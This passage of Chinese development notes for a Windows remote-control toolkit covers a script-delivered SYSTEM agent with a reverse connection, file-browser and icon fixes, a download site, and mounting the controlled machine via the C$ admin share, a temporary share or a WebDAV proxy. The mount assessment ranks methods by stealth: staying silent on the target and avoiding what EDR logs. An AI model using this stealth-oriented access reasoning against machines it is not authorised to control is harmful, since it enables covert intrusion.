动错文件的严重问题**。下面按严重程度排，全部已修。

### ① 危险：路径框改过但没刷新时，删除/改名/复制会作用在**上一个目录**

文件列表的内容来自上一次 `refresh`，而删除拼远端路径用的是 `self._cur_path`。用户把路径框
改成 `D:\` 却没按「进入」就点删除，删的其实是 `C:\`（旧目录）下的同名文件——看起来「明明在
D 盘」，实际动了别的盘。这是**数据破坏**级别的问题，不是体验问题。

修法：新增 `FilesPage._synced_path()`，所有文件操作（下载/上传/新建/改名/复制/删除）都先过它：

```python
typed = norm_remote(self.v_remote_path.get().strip())
if typed != self._cur_path:
    self.show_error("路径已改成 %s，但列表还是 %s：正在按新路径刷新，请刷新后重新选择"
                    % (typed, self._cur_path or "（未加载）"))
    self.refresh()
    return None          # 调用方拿到 None 就中止，不做任何写操作
```

宁可「这次没删成」，也不能删错。

### ② 命令终端里执行失败，终端里什么都没有

`_exec()` 只传了 `on_done`，失败落到 `host.run` 的默认 `on_error` → 写进**会话日志**。
而用户在「命令终端」页签盯着黑底区域，那边一个字都没有，很容易以为命令「没输出」。

修法：`on_error=self._failed` → 终端里追加红色 `[错误] …` 并同时写日志。与 1.23.2 修的
文件操作是同一类问题（失败信息写到了用户看不见的地方）。

### ③ PowerShell 模式下，改过的端口/等待时间从不会被记住

上一版加持久化时，7 行 `prefs.put` 写在了 `if mode == "python"` 分支里 —— 也就是说用
PowerShell 模式（默认模式！）时，改端口、改等待秒数，重启后又回到默认值。

修法：抽成 `_remember_fields()`，两种模式都记；并且**只写真正变了的键**（以前每次投放
无脑写 7 次盘，每次都是一轮读-改-写）。

### ④ 命令历史只增不减（`CMD_HISTORY_MAX` 是个死配置）

`config/limits.py` 里 1.23.0 就定义了 `CMD_HISTORY_MAX = 200`，但 `cmd.py` 从来没读过它：
`self._hist.append(cmd)` 无限增长。排障一下午之后按 ↑ 要按几十次，还占内存。

修法：`_remember()` 里裁剪并**同步 `_hist_pos`**（不同步的话第一次按 ↑ 会取到空串）。

### ⑤ 下载「正在被写入」的文件会得到截断文件，而且报告成功

界面把 `LS` 时的 `size` 快照传给 `download(size=...)`。下载循环以快照为准：文件在下载期间
变大（日志、正在录制的视频），下完 `done == size` → 判定成功，实际少了尾巴。

修法：`download(..., verify=True)` 在显式给了 `size` 时结束前再 `stat` 一次复核：

```text
远端文件在下载期间发生变化（5 → 9 字节），已丢弃这份不完整的副本，请重试
```

并删掉本地半成品。目录下载传 `verify=False`（几千个文件各多一次往返不值当），单文件下载
默认开启。

### ⑥ 目录下载：一个子目录没权限，整次下载全废

`download_dir` 遍历时 `self.ls()` 抛错没有任何保护：`C:\Users\*\AppData` 里随便一个
ACL 拒绝的子目录就会让整个下载失败，前面的进度全白做。

修法：单个 `ls` 失败时**记进 `last_skipped` 继续走**，连接真断了才整体失败；界面在完成时
明确报「有 N 个目录没下下来：…（拒绝访问）」，而不是只报「完成」让用户以为全拿到了。

顺带：截图保存到只读/无权限目录也是直接抛进 Tk 回调（用户看不到），已改成红字提示。

### 自检

| 新增 | 覆盖 |
| --- | --- |
| `Agent 下载护栏(大小复核/跳过无权限目录)` | 远端变大必须报错且删半成品；`verify=False` 放行；子目录 `ERR` 时跳过并仍下完其余文件 |
| GUI 冒烟追加 | 命令失败必须在终端出现 `[错误]`；历史裁剪到上限后 ↑ 仍可用；路径未同步时 `_synced_path()` 必须返回 `None` |

门禁全绿：196 模块 0 违规、`--selftest` OK、`smoke.py` ALL PASS、`gui_smoke.py` OK、
21 张截图与指纹一致。

### 还没做、建议下一步的四项（按性价比排序）

1. **脚本分发没有一次性令牌**。`ScriptServer` 把 `/agent.ps1`、`/agent.py` 挂在 `0.0.0.0` 上，
   同网段任何人都能 GET 到脚本全文（里面含回连 IP/端口）。低成本的改进是路径带随机串
   （`/agent-<token>.ps1`）并校验来源 IP；要动 `build_*_cmd3` 与 CLI 的默认路径，属于行为
   变更，所以这一版没做。
2. **`put_file` 取消后远端留半截文件**。协议里没有「删除」，只能在错误信息里让用户手动清理。
   有了 1.23.2 的 `RM` 其实可以在客户端补一刀（`except` 里调 `op("RM", remote)`），
   但要先确认对端脚本版本支持。值得做，但需要一次真机验证。
3. **`ls` 大目录无上限**。几万个文件的目录会一次性读入并排序，界面会卡几百毫秒。
   建议加 `LS_LIMIT`（如 5000）并在列表下方提示「只显示前 N 项，请用路径缩小范围」。
4. **监听只接第一个回连**。目标机若被重复触发（脚本跑两次），第二个连接进来后不会被处理，
   而是挂在 backlog 里直到超时。当前用法（一次投放一个目标）不会踩到，但「批量投放」时会。

### 未在本环境验证的部分

- ①③⑥ 的行为在 GUI 冒烟里用替身验证过逻辑；真实 Windows 上「ACL 拒绝的目录」「正在被写的
  日志文件」这两类现场没跑过。
- ⑤ 的复核只在假 Agent 上验证（远端大小 5→9），真实慢链路上多一次 `STAT` 往返的耗时没测。
## 66. 文件浏览加上系统图标（1.24.0）+ 挂载为网络驱动器的可行性评估

### 一、图标：已实现（方案 A，本机 shell 图标）

思路：**不向被控机要图标**。远端文件名在本机并不存在，也不需要存在——
`SHGetFileInfoW` 加 `SHGFI_USEFILEATTRIBUTES` 只按扩展名问「这种类型长什么样」，
返回系统关联的图标（**操作者自己那台 Windows 的样式**）。机房镜像统一，观感和
被控机一致，但零往返、零协议改动。

链路：

```text
扩展名 → SHGetFileInfoW(USEFILEATTRIBUTES|SMALLICON) → HICON
       → GetIconInfo（颜色位图 + 掩码位图）→ GetDIBits(32bpp) → RGBA
       → core/png.encode_rgba → tk.PhotoImage(data=base64)
```

| 文件 | 职责 |
| --- | --- |
| `core/png.py` | 最小 PNG 编码器（8 位 RGBA、filter 0）。**不引 Pillow**——只为 16×16 图标加一个第三方依赖不值 |
| `platform/win/shell_icons.py` | HICON → PNG 字节；`available()` / `small_icon_size()` / `icon_png(key)`，带按类型缓存 |
| `app/.../agent/icons.py` | `IconSet`：扩展名 → `PhotoImage`，**缓存的是 PhotoImage 本身** |
| `app/.../agent/files.py` | 树改成 `show="tree headings"`，名称移到 `#0`、图标跟着它走 |

三个必须记住的点：

1. **`PhotoImage` 必须自己保活**。Tk 不持有引用，局部变量一回收图标就整片消失
   （表现为「刚打开有图标，过一会儿全没了」）。`IconSet` 缓存的就是 PhotoImage。
2. **`show="headings"` 放不了图标**。图标只能挂在 `#0` 树列上，所以名称挪到 `#0`，
   size/mtime 仍是普通表头列。
3. **行高跟随 DPI**。已声明 PMv2，`GetSystemMetrics(SM_CXSMICON)` 给的是缩放后的尺寸
   （100% = 16、150% = 24）；`IconSet` 启动时把全局 `Treeview` 行高调到放得下。

#### 真机验证（windows-latest，run 46916543450）

Linux 上只能验证「不崩、退化成没图标」，所以整条链路又推了一次 CI 探针
（`scripts/ci/icon_probe.py` + `.github/workflows/win-icon-probe.yml`）：

```json
{ "available": true, "icon_size": 16, "cache_stable": true,
  ".txt":  { "ok": true, "width": 16, "height": 16, "bytes": 158, "distinct_colours": 11,  "alpha_ratio": 0.738 },
  ".exe":  { "ok": true, "bytes": 344, "distinct_colours": 53,  "alpha_ratio": 0.738 },
  ".zip":  { "ok": true, "bytes": 655, "distinct_colours": 162, "alpha_ratio": 0.766 },
  "<dir>": { "ok": true, "bytes": 404, "distinct_colours": 65,  "alpha_ratio": 0.473 } }
```

`alpha_ratio` 0.47–0.89、`distinct_colours` 10–162，说明是真图标且有真实透明
（文件夹圆角占比更小，符合预期）。

**这次 CI 抓到了两个本机绝对发现不了的 bug**，值得记下来：

| # | 症状 | 根因 |
| --- | --- | --- |
| 1 | 8 个图标全是 `alpha_ratio: 0.0`（全透明，界面上等于没有图标） | 只处理了「32 位图标自带 alpha」这一种情况。24 位 + 掩码的老式图标颜色位图 alpha 全是 0，透明信息只在掩码里。修法：先看颜色位图有没有非零 alpha，没有才用掩码推导 |
| 2 | 修完 1 之后 `alpha_ratio` 变 1.0、PNG 只有 81 字节、首像素纯黑 | `GetDIBits` 对图标这种 DDB 必须传兼容 DC，`hdc=NULL` 只在位图是 DIB section 时合法。传 NULL 会**静默失败返回 0**，整张图读成 0 → 纯黑方块。修法：`CreateCompatibleDC` 后再读 |

探针现在把这两类症状都当失败：`alpha_ratio == 0`（全透明）与
`distinct_colours <= 1`（纯色 = 位图没读到）。

### 二、把被控机映射成网络驱动器：只评估，不实现

前提是**被控机完全静默**：不弹窗、不新增可见状态、不改它的账户与共享。按这个标准筛：

| 方案 | 被控机要不要动 | 静默程度 | 结论 |
| --- | --- | --- | --- |
| ① 直连 `\\host\C$` | **不用动**（管理员共享本就存在） | 目标机无弹窗、无新状态 | **首选**，但需 445 通 + 有效管理员凭据 |
| ② Agent 建共享 / 建账户 | 要动 | 无弹窗，但新增共享表项、账户状态、防火墙规则；`net share`/`net user` 是高危行为，EDR 必记 | **不建议** |
| ③ 操作机侧 WebDAV 代理 | **完全不动** | 目标机零痕迹（仍走已有反连通道） | 可行，工作量 3–5 天 |
| ④ WinFsp 用户态文件系统 | **完全不动** | 同上 | 体验最好，但要在操作机装驱动，1–2 周 |
| ⑤ RDP 驱动器重定向 | 要开会话 | 会锁被控机桌面 | 机房场景排除 |

**只有 ① 在条件满足时能"既静默又零开发"**：

- SMB 客户端在被控机上不显示任何界面（`net use` 是命令行工具，不给目标机发通知）；
- 但前提是：445 可达（Windows 防火墙的「文件和打印机共享 (SMB-In)」默认**阻断入站**）、
  存在可用管理员凭据。
- 两个现实拦路石：Win10/11 起**内置 Administrator 默认是禁用状态**；机房里同口令
  镜像能用，不同口令就得动目标机（启用账户/改密码/放开防火墙）——那就不是"静默"了。

**③ 是唯一在"被控机完全不动"前提下能保证实现的路线**，代价与边界：

- 实现 PROPFIND/GET/PUT/MKCOL/DELETE/MOVE/COPY/**LOCK·UNLOCK**。Explorer 对 WebDAV
  的经典坑是缺 LOCK，Office/WPS 打开文档会报"只读"或卡住；
- 操作机侧要开 `WebClient` 服务并置 `BasicAuthLevel=2`（明文 HTTP 的 Basic 认证），
  这是**操作机自己**的注册表，与被控机无关；
- 吞吐受现有行协议限制（上行 3072 字节/行、base64）。改配置文件、看日志、拷图片够用，
  搬 GB 级镜像很难受——真要提速得换成长度前缀二进制帧。

**务实替代**：把目录递归拉到本地临时目录 → `explorer.exe` 打开 → 改完按 mtime 增量回传。
零协议改动、零风险，对"改配置/换 DLL/看日志"这类排障足够用。

## 67. 下载站（与工具本体无关的一条部署记录）

发版包越来越多，靠聊天工具传来传去很别扭，所以给 `dist/` 挂了一个下载页：
**https://dl.nyxfox.top/**（另有 IP 直连 `http://45.207.220.121:8092/` 作应急）。

### 架构：服务在前，nginx 在后

```text
用户 ──► nginx :443 (TLS, dl.nyxfox.top) ──► 127.0.0.1:8092
                                                    │
      os-easy-dl.service (python3, 标准库) ──────────┘
        ├─ GET /            → 扫描 dist/ 现渲染 Material 3 页面
        └─ GET /<name>.zip  → 直发文件（只放行 *.zip / *.sha256）
```

先有服务、再由 nginx 反代，是为了留一条**不依赖域名与证书**的路：证书出问题、DNS
抽风时，`http://IP:8092/` 照样能下包。

为什么不是「nginx 直接 root 到 dist」：那样只能给裸目录索引，或者要在构建时预生成静态页。
服务端渲染的好处是**包一落地，刷新就能看到**，不需要任何重新生成步骤；而且同一份 URL
两条路都通。整个服务只读、无状态、零第三方依赖（机房 pip 源未必通）。

### 三个文件

| 文件 | 职责 |
| --- | --- |
| `scripts/site_render.py` | 扫描目录 → 渲染 HTML。**纯函数**，不写文件、不碰网络，能被单测直接调 |
| `scripts/dl_server.py` | HTTP 服务（`ThreadingHTTPServer`）。路由、白名单、页面缓存、下载日志 |
| `scripts/site.py` | 可选的静态导出（留档 / 想临时改回 nginx 直发时用）。日常发版**不需要**跑 |

渲染逻辑只有一份：线上页面与静态导出用同一个模块，不会出现「服务端和导出页长得不一样」。

### 几个刻意的选择

- **白名单而不是黑名单**：只放行 `^/[A-Za-z0-9._-]+\.(zip|sha256)$`，从协议层就堵死
  `../` 与盘符逃逸（实测 `/.site-cache.json`、`/../dist/index.html` 均 404，`%2e%2e%2f` 400）。
- **页面缓存 2 秒 + 目录签名失效**：渲染要算 80 个包的 SHA-256，不能每个请求都算；
  但目录 mtime 一变就立刻重算，避免「发了新版页面还是旧的」。
- **哈希直接发给前端**：页面上每个包都能一键复制 SHA-256，配合说明里的
  `certutil -hashfile ... SHA256` 让用户自己核对。
- **下载打一行日志**：时间 / 真实 IP（取 nginx 的 `X-Real-IP`）/ 文件名 / 体积，走 journald。
- **`Cache-Control` 分流**：页面 `no-cache`；`-latest.zip` 会变所以也 `no-cache`；带版本号的
  文件其实可以长缓存，但为了不给人「下到旧包」的错觉，统一短缓存。

### 界面

<p align="center">
  <img src="docs/screenshot-dl-site.png" alt="下载站（桌面宽度）" width="760">
</p>

<p align="center">
  <img src="docs/screenshot-dl-site-narrow.png" alt="下载站（窄屏）" width="340">
  <img src="docs/screenshot-dl-site-dark.png" alt="下载站（深色）" width="420">
</p>

### 前端

Material 3 baseline（紫系）令牌，并且按 M3 的规范选变体，不是「套个紫色」：

| 元素 | M3 变体 | 做法 |
| --- | --- | --- |
| 主卡片 | elevated | `surface-container-low` + 轻阴影，**无描边** |
| 列表 / 说明块 | filled | `surface-container`，**无描边** |
| 按钮 | filled / tonal / outlined | 40dp 高、20dp 全圆角；悬停与按下是**状态层**（叠加 `currentColor` 8% / 10%），不是调亮度 |
| chip | assist | `secondary-container` 底、32dp 高、8dp 圆角 |
| 列表表头 | label-large | 12/16、`.15px` 字距，**不全大写**（全大写是网页习惯，不是 M3） |
| 分隔线 | — | `outline-variant`，只在行之间，不给容器加外框 |

**零外部依赖**——没有 CDN 字体、没有图标库，图标是内联 SVG，机房断外网也能正常打开。
浅色/深色跟随 `prefers-color-scheme`，两套都实测过。最近 8 个版本直接列出，
其余 73 个收进 `<details>`，不至于一屏铺成墙。

首页顶部有两个包，**含义不同**（文案一度写反过，点错一次就会以为下载坏了）：

| 按钮 | 文件 | 内容 |
| --- | --- | --- |
| 下载精简版 | `OsEasy-ToolKit-latest.zip`（固定链接） | 不含 `docs/` 截图，约 0.5 MB，永远指向最新构建 |
| 下载完整版（vX.Y.Z） | `OsEasy-ToolKit-vX.Y.Z-<时间>.zip` | 含 `docs` 与 21 张截图，约 3.4 MB，内容不再变化 |

窄屏实测：485px 视口下无横向溢出（截图里的「被裁」是 Chromium 无头模式把布局宽度
锁在 485、而截图窗口设成 390 造成的裁剪错觉，`scrollWidth == clientWidth` 已确认）。

### 服务与证书

```text
systemd:  os-easy-dl.service   (enabled, Restart=always, PrivateTmp, ProtectSystem=full)
证书:     Let's Encrypt ECC，acme.sh webroot 方式，与 dsh/alist 同一套 CA
续期:     已有 cron  "18 5,11,17,23 * * *  acme.sh --cron"（装证书时带了 nginx -s reload）
nginx:    /www/server/panel/vhost/nginx/dl.nyxfox.top.conf（80 只留 ACME + 跳转，443 反代）
```

证书**用 Let's Encrypt 而不是 acme.sh 默认的 ZeroSSL**：与这台机器上已有站点保持同一条
信任链，少一个依赖。装证书时容易踩的坑是「先装证书、后换 CA」——文件还是旧的，
必须重跑一次 `--install-cert`。

### 还没做的

- 没有统计/访问分析，只有 journald 里的下载日志（够看「有没有人在下」）。
- 没有 Range 支持：断点续传会用不上，3 MB 的包影响很小，真要加是十几行的事。
- 包体从 3 MB 往上涨的时候，可以考虑给 `/latest` 加个 302 到具体版本，省一次重命名。

## 68. 挂载页：三种方案把被控机挂成本机盘符（1.25.0）

新增第 12 个页签「挂载」。三种方案都实现，用户自己选：

| 方案 | 怎么连 | 被控机动不动 | 前置条件 |
| --- | --- | --- | --- |
| **1. 管理员共享（C$）** | 直接 `net use Z: \\\\host\\C$` | **零改动** | 445 可达 + 管理员口令 |
| **2. 临时 SMB 共享** | Agent 以 SYSTEM 执行 `net share`，再挂那个共享 | 多一条共享记录（卸载自动删） | 445 + 口令 + Agent 在线 |
| **3. WebDAV 代理** | 本机起 WebDAV 端点，请求经 Agent 通道转发 | **完全不动** | Agent 在线 + 本机 WebClient |

### 为什么三种都要做

三种不是「三个近似选项」，而是三种**代价结构**不同的取舍：

- 方案 1 最快、零痕迹，但要求 445 通且口令已知——机房里常用镜像同口令，往往直接可用；
- 方案 2 适合「445 通、但 C$ 被策略关掉」的机器，代价是目标机多一条共享（可见、可审计）；
- 方案 3 适合「445 被安全组封死」或「不允许在目标机留任何东西」，代价是本机要开 WebClient、
  吞吐低于 SMB。

界面把「被控机会不会被改动」写在方案描述里，由使用者决定，而不是替他们选。

### 方案 3 的实现（三方案里唯一有真正工程量的）

`features/mount/webdav.py` 是一个 480 行的 WebDAV 服务，把 Agent 的 `stat/ls/get_chunk/
put_file/op` 包装成 HTTP：

| 方法 | 说明 |
| --- | --- |
| `OPTIONS` | 声明 `DAV: 1,2`、`MS-Author-Via: DAV` |
| `PROPFIND` Depth 0/1 | 返回 `getcontentlength`/`getlastmodified`/`resourcetype`/**`Win32FileAttributes`** —— 少最后一项 Explorer 分不出文件夹 |
| `GET`/`HEAD` | 支持 `Range`（206 + `Content-Range`），断点续传与 Office 的局部读都靠它 |
| `PUT` | 落到临时文件再走 `agent.put_file` |
| `MKCOL`/`DELETE`/`MOVE`/`COPY` | 分别映射到 `MKDIR`/`RM`/`REN`/`CP` |
| `LOCK`/`UNLOCK` | **假实现**：发一个固定 token，不真加锁 |

`LOCK` 为什么故意不做真锁：Explorer 与 Office 保存前都会 LOCK，真锁会让「两个窗口同时
打开」变成一连串 423 Locked；而本工具的用途是运维排障，不是多用户并发编辑。假 token
让「编辑器认为拿到了锁」，实际仍然允许别的连接读。

### 被控机零改动这件事，具体是哪些

方案 3 挂载时，**目标机上不会发生任何事**：不开端口（请求走已有的反连 TCP）、不建共享、
不改防火墙、不建账户。所有改动都在操作者本机：

- 启动 `WebClient` 服务（默认是手动触发，通常没在跑）；
- `HKLM\\SYSTEM\\CurrentControlSet\\Services\\WebClient\\Parameters\\BasicAuthLevel` 设为 2
  ——不设这个，Windows 拒绝在 http（非 SSL）上做 Basic 认证，`net use` 只会报一个与真实
  原因无关的「系统发生 67 错误」；
- 卸载时**自动还原**原值（`MountService.unmount` 里记了原 level）。界面上的「准备 WebClient」
  按钮做前两步，「检测前置条件」只检查不改。

### 失败必须能回滚

`features/mount/service.py` 的规则：**建了什么就负责清什么**。

- 方案 2 建了共享但 `net use` 失败 → 立刻 `net share /delete`，不在目标机留垃圾；
- 方案 3 端点起来了但挂载失败 → 关掉端点，并还原 BasicAuthLevel；
- 卸载失败不会把异常抛给界面，而是回一句可操作的话（比如「盘符还被占用，先关掉打开着的
  资源管理器窗口」）。

### 错误翻译

`domain/netdrive.py` 把 `net use` 的错误码翻成「下一步该干什么」，而不是复述原文：

| 码 | 含义 |
| --- | --- |
| 53 | 找不到网络路径：445 被防火墙/安全组挡住，或目标机文件共享服务没开 |
| 67 | SMB：共享名不存在（C$ 可能被策略关闭）／WebDAV：WebClient 没启动或基本认证被禁 |
| 1219 | 已有同名连接用不同凭据打开：先卸载那个盘符，或换一个 |
| 1326 | 用户名或口令不对（也可能目标机禁用了该账户） |
| 85 | 盘符已被占用 |
| 5 | 拒绝访问：凭据有效但权限不足（需要管理员组） |

同一个错误码在 SMB 与 WebDAV 下含义不同（67 就是典型），所以翻译表按方案分开查。

### 自检

| 测试 | 覆盖 |
| --- | --- |
| `挂载三方案(命令构造/错误翻译/盘符)` | 盘符归一化、空闲盘符过滤、目标校验、UNC 拼装、`net use` argv（**口令作为独立参数，不拼 shell 串**）、两套错误表、`net use` 输出解析 |
| `WebDAV 代理端点(PROPFIND/Range/PUT/LOCK/只读)` | 真起 HTTP 服务 + 假 Agent：401 带 WWW-Authenticate、OPTIONS 能力、Depth 1 列表含大小与 `collection`、Range 206、PUT 回写、MKCOL/MOVE/COPY/DELETE、LOCK token、路径逃逸 400、只读 403 |
| `挂载前置体检(Agent/WebClient/目标校验)` | 缺 Agent / 缺 WebClient / 非法主机各自报清楚；未知方案拒绝 |
| GUI 冒烟 | 三个单选都在、盘符下拉非空且默认值合法、方案 1 与方案 3 的控件启用状态相反、方案 3 无 Agent 时检测即报缺 Agent、卸载空会话不抛 |

门禁：207 模块 0 违规、`--selftest` OK、`smoke.py` ALL PASS、`gui_smoke.py` OK。

<p align="center">
  <img src="docs/screenshot-mount.png" alt="挂载页" width="900">
</p>

### 未在本环境验证的部分

- **方案 1/2 的 `net use` 没有真机跑过**：Linux 上没有 net.exe，只有命令构造与错误翻译
  被单测覆盖。真实环境要验的是「445 通不通、口令对不对」——这两件事本机无从得知。
- **方案 3 只在 Linux 上验证了 WebDAV 协议层**（服务端就是普通 HTTP，跨平台一致）；
  **Windows 侧的两件前置没验**：WebClient 服务能否被 `sc start` 起来、BasicAuthLevel 改动
  是否被策略覆盖。这两步在机房机器上点一次「准备 WebClient」就能确认。
- Explorer 的兼容性有已知风险：它对 `PROPFIND` 的属性集很挑，某些 Windows 版本会额外请求
  `quota-available-bytes` 等属性；本实现靠「不认识的属性回 200 空值」蒙混，是否够用需要
  在真机上开一次资源管理器才算数。
## 69. 文件夹图标显示成盘符图标（1.25.1，真机 bug）

### 症状

用户反馈：9030 → SYSTEM Agent → 文件浏览里，**文件图标正常，文件夹却是 Windows Logo / 盘符那种图标**，
不是黄色文件夹。

### 根因：给目录传了空路径

`platform/win/shell_icons.py` 里取目录图标用的是：

```python
SHGetFileInfoW("", FILE_ATTRIBUTE_DIRECTORY, ..., SHGFI_ICON | SHGFI_SMALLICON | SHGFI_USEFILEATTRIBUTES)
```

当时想的是「目录不看扩展名，路径给空就行，反正有 USEFILEATTRIBUTES 不会碰磁盘」。
**但空路径会被 shell 当成「盘根」**，于是返回驱动器图标。Linux 上完全测不出来：那边压根没有
shell 图标，走的是退化路径（返回 none），截图里也看不到图标。

### 用 CI 把几种取法实测了一遍

在 windows-latest 上对同一批候选逐个取图标，解码 PNG 后统计「黄色像素占比」
（`yellow_ratio`：R>140 且 R+G>2B+60 的像素 / 不透明像素）：

| 取法 | PNG 字节 | 颜色数 | yellow_ratio | 结论 |
| --- | --- | --- | --- | --- |
| **`""` + DIRECTORY**（旧实现） | 404 | 65 | **0.0** | 盘符 / Logo 图标 ← 就是这个 bug |
| `"C:\\"` + DIRECTORY | 404 | 65 | 0.0 | 与空路径**完全相同**，证实空路径等于盘根 |
| `"folder"` + DIRECTORY | 604 | 148 | 1.0 | 黄色文件夹 |
| `C:\\Windows` + DIRECTORY | 604 | 148 | 1.0 | 黄色文件夹 |
| `C:\\Windows` 真实目录（不带 USEFILEATTRIBUTES） | 604 | 148 | 1.0 | 黄色文件夹 |

两行 404 字节的数据是关键证据：空路径与 `C:\\` 得到**逐字节相同**的图标，不是巧合，
说明 shell 把空字符串按盘根解析了。

### 修法

`folder_icon_png()` 优先用**真实存在的系统目录**（`%SystemRoot%` → `%windir%` →
`%ProgramFiles%`），并且**不带** `USEFILEATTRIBUTES`——这样拿到的是「本机这种类型的真实图标」，
用户改过文件夹外观也跟着走；都取不到才退回 `"folder"` 这个假名 + 属性查询。

```python
FOLDER_PATHS = ("SystemRoot", "windir", "ProgramFiles")
```

同时把底层取图收敛成一个入口 `icon_png_for(path, is_dir, use_attributes)`，探针、自检与
正式代码共用同一段 `SHGetFileInfo` 调用，不再各写一份。

### 探针加了硬门禁

`scripts/ci/icon_probe.py` 现在会把六种取法全跑一遍写进 `folder_strategies`，并对**最终选用**的
图标断言 `yellow_ratio >= 0.15`：

```text
文件夹图标不是黄色（更像盘符图标）：yellow_ratio=0.0，各取法见 folder_strategies
```

之前的探针只查「全透明」与「纯色」，而这次的 bug 图标既不透明也不是纯色（65 种颜色），
所以那种检查方式根本发现不了——必须看**色相**。

### 回归测试

新增 `目录图标取法(不给目录传空路径)`：

- `FOLDER_PATHS` 不能有空串；
- 用替身记录 `folder_icon_png()` 实际传下去的每个路径，**都必须非空且 is_dir=True**；
- `DIR_KEY` 必须走 `folder_icon_png`，不能走通用文件那条路；
- 文件那条路仍要带 `USEFILEATTRIBUTES`（远端文件本机不存在，不能碰磁盘）。

### 自检

207 模块 0 违规、`--selftest` OK、`smoke.py` ALL PASS、`gui_smoke.py` OK、22 张截图一致。

### 未在本环境验证的部分

- 修好后的**视觉结果**仍只能在真机确认：Linux 上 `folder_icon_png()` 直接返回空（走退化路径），
  自检只能证明「调用参数正确」。CI 已证明同样参数在 Windows 上得到 yellow_ratio 1.0 的图标，
  但目标机器的主题/自定义文件夹外观是否影响结果，需刷新一次页面确认。
- 如果目标机的文件夹图标被定制过（比如某个目录设了自定义图标），本工具统一用
  `%SystemRoot%` 的图标，不会跟随每个目录的个性化外观——那样要为每个目录单独取图标，
  代价太高且远端路径在本机并不存在。
## 70. 「上一层」的边界：UNC 路径会退到单个反斜杠（1.25.3）

### 问题

用户问：「一直点『上一级』，最后会到哪个文件夹？」实测 `remote_parent` 的连续输出：

| 起点 | 轨迹 | 停下位置 |
| --- | --- | --- |
| `C:\Windows\Temp` | `C:\Windows` → `C:\` → `C:\` | **`C:\`**，幂等 |
| `D:\a\b\c` | `D:\a\b` → `D:\a` → `D:\` → `D:\` | **`D:\`** |
| `\\10.13.0.5\C$\Windows` | `\\10.13.0.5\C$` → `\\10.13.0.5` → `\\` → `\` → `\` | **单个 `\`** ← 错 |

盘符路径的边界是对的；**UNC 路径越过了共享边界**。`\\host\share` 之上没有目录，
只有主机名，而旧实现只认「盘符 + 反斜杠」这一种形状，于是一路退到单个 `\`。

单个 `\` 不是合法远端路径：PowerShell 把它当「当前驱动器根」，于是从共享目录
**莫名掉到 C 盘根**，而且再也上不去。若目标机的工作目录不是 C:，结果还更随机。

### 修法

`features/agent/paths.py::remote_parent` 增加 UNC 分支：共享层就是边界，返回自身。

```python
if p.startswith(BS * 2):
    body = p[2:]
    head, _, name = body.rpartition(BS)
    if not head or not name:
        return BS * 2 + body        # 只剩 host：停在原处
    if BS not in head:
        return BS * 2 + body        # host\share 就是边界
    return BS * 2 + head
```

修后轨迹：`\\10.13.0.5\C$\Windows` → `\\10.13.0.5\C$` → `\\10.13.0.5\C$`（幂等）。

顺带把反斜杠改成常量 `BS = chr(92)`，与 `domain/netdrive.py` 一致——这个函数此前就是
因为多层转义数错才在 UNC 上失效的。

### 回归测试

`上一层边界(盘根/UNC 共享幂等)`：盘符逐级向上停在盘根且幂等；UNC 逐级向上停在共享且
幂等，并断言**任何一步都不等于单个反斜杠**；空串/根输入不炸；正斜杠写法等价。

### 自检

207 模块 0 违规、`--selftest` OK、`smoke.py` ALL PASS、`gui_smoke.py` OK、22 张截图一致。

### 未在本环境验证的部分

- 目标端 `LS` 对共享根 `\\host\share` 的返回（PowerShell 列共享根目录）没有真机跑过；
  Linux 上只能验证路径计算本身。
## 71. SYSTEM Agent 页面重排（1.26.0）

### 先量化问题

改造前实测（1360x860 窗口、9030 → SYSTEM Agent 子页）：

| 区域 | 高度 | 占面板 |
| --- | --- | --- |
| 顶部「投放与连接」框 | 174 px | **23%** |
| 子页签（命令终端/文件浏览/会话日志） | 538 px | 71% |
| 进度条 + 传输文字 | 37 px | 5%（**空闲时也常驻**） |

其中顶部框内「高级参数」区占 104 px / 16 个控件，而**默认的 PowerShell 模式**下有一半是禁用控件
（解释器下拉、解释器路径、探测按钮、回退勾选）——占着地方却什么都干不了。

### 六处改动

| 项 | 改动 | 效果 |
| --- | --- | --- |
| **A 命令栏压成一行** | 目标 / 投放 / 断开 / 状态 / 授权 一行放完 | 174 → 31 px |
| **B 高级设置折叠** | 端口、模式、解释器、回退收进折叠区，默认收起；收起时用一行摘要交代现状 | 省 104 px，PS 模式的死控件跟着一起藏 |
| **C 进度按需出现** | 传输时才 `grid()`，完成后按 `patch.progress_hide_ms` 自动收起 | 空闲省 37 px |
| **D 会话日志改底部面板** | 页签只留「命令终端 / 文件浏览」，日志变成可拖动面板，首次布局定位 82% | 日志常驻可见，少一次页签切换 |
| **E 状态带身份** | `● 已连接 LAB\student\|1\|LAB-PC007`；投放后摘要显示本次真实端口 | 不用翻日志确认连的是哪台 |
| **F 静态说明进提示** | IEX 兼容性、auto 尝试顺序、端口挑选规则移入 `config/tooltips.py` | 界面只留必要信息 |

摘要行的样子（收起状态）：

```text
高级设置  ☐   端口 自动 · PowerShell · 等待 120 秒
```

投放成功后变成 `端口 脚本 8080 / 反连 4444（本次）· Python · 解释器 python.exe · 等待 120 秒`
——自动挑选端口时，摘要显示的是**本次真正用到的端口**，不是占位默认值。

### 改造后实测

| 区域 | 高度 | 变化 |
| --- | --- | --- |
| 命令栏 + 折叠开关/摘要 | **52 px（7%）** | −122 px |
| 子页签（命令终端/文件浏览） | **571 px（75%）** | 比原先 538 px 还大 6% |
| 会话日志（常驻） | 120 px | 原来要切页签才看得到 |
| 进度条（空闲） | **0 px** | −37 px |

关键点：**控制区省下的 122 px，没有变成空白**——主工作区反而比原来更高（538 → 571），
因为日志不再占一个页签位。分隔条可拖动，想要更大的日志区自己拉。

<p align="center">
  <img src="docs/screenshot-agent.png" alt="SYSTEM Agent 页（1.26.0）" width="900">
</p>

### 实现细节

- **折叠**用 `grid()/grid_remove()`，不销毁控件（状态与绑定都保留）；
- **摘要刷新**挂在这些变量上：`v_http/v_rev/v_wait/v_auto_port/v_interp/v_py_exe` 的
  `trace_add`，改任何一个立刻反映；
- **日志面板**是 `ttk.Panedwindow`（垂直），`LogPage` 新增 `height` 参数（默认 6 行）；
  首次布局后 `after_idle` 把分隔条放到 82%，**只做一次**，之后用户拖动不会被覆盖；
- **进度条**的收起用 `after` + 一个 id，新传输开始时先 `after_cancel`，避免「刚显示就被上一次的定时器收掉」；
- **取消按钮**平时 `grid_remove()`，投放时才出现——它只在投放过程中有意义；
- 属性层面的旧入口（`lbl_ports`、`lbl_mode_hint`）已移除，新增 `lbl_summary/chk_adv/adv/v_adv/split/e_ahost`
